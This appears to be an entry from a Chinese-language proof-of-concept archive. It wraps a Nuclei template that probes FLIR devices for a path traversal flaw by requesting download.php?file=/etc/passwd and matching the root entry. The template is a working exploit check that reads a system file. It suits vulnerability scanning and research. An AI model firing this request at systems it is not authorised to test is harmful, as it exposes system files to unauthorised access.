---
title: 'flir-path-traversal: Flir - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Flir
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flir-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/XVoyJPAawXlUgSz6c601PoKjm_WzMVcxM8lMjm-x7QCwBMl-sfQOhATWbUXXv3J9WhPePdAVrWUjZ2E7Xiedclzk04ay7OQ
references:
- https://github.com/shubham-rooter/Nuclei-custom-templates/blob/main/flir-path-traversal.yaml
- https://github.com/advisories/GHSA-rvx6-587f-87jf
- https://www.tenable.com/plugins/ot/505189
- https://dbugs.ptsecurity.com/vulnerability/PT-2022-23776
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/flir-path-traversal.yaml
- https://app.opencve.io/cve/?vendor=flir
- http://packetstormsecurity.com/files/168116/FLIR-AX8-1.46.16-Traversal-Access-Control-Command-Injection-XSS.html
---

# flir-path-traversal: Flir - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XVoyJPAawXlUgSz6c601PoKjm_WzMVcxM8lMjm-x7QCwBMl-sfQOhATWbUXXv3J9WhPePdAVrWUjZ2E7Xiedclzk04ay7OQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Flir
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Flir is vulnerable to local file inclusion.

## PoC

```yaml
id: flir-path-traversal

info:
  name: Flir - Local File Inclusion
  author: pikpikcu
  severity: high
  description: Flir is vulnerable to local file inclusion.
  reference:
    - https://juejin.cn/post/6961370156484263972
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: flir,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/download.php?file=/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210091cf59b2ce544d8a8c98cfe5b6afe3ac6c2f8931a11e04ee742ab17c9ba44caf022013036efe5222cb4b60f6bda3ad2b28b83d86023c1ff3a8727b6e7ee5f6336a77:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flir-path-traversal-flir-local-file-inclusion.yaml`](../../pocs/2025/2025_flir-path-traversal-flir-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/flir-path-traversal.yaml
- https://github.com/shubham-rooter/Nuclei-custom-templates/blob/main/flir-path-traversal.yaml
- https://github.com/advisories/GHSA-rvx6-587f-87jf
- https://www.tenable.com/plugins/ot/505189
- https://dbugs.ptsecurity.com/vulnerability/PT-2022-23776
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/high/flir-path-traversal.yaml
- https://app.opencve.io/cve/?vendor=flir
- http://packetstormsecurity.com/files/168116/FLIR-AX8-1.46.16-Traversal-Access-Control-Command-Injection-XSS.html
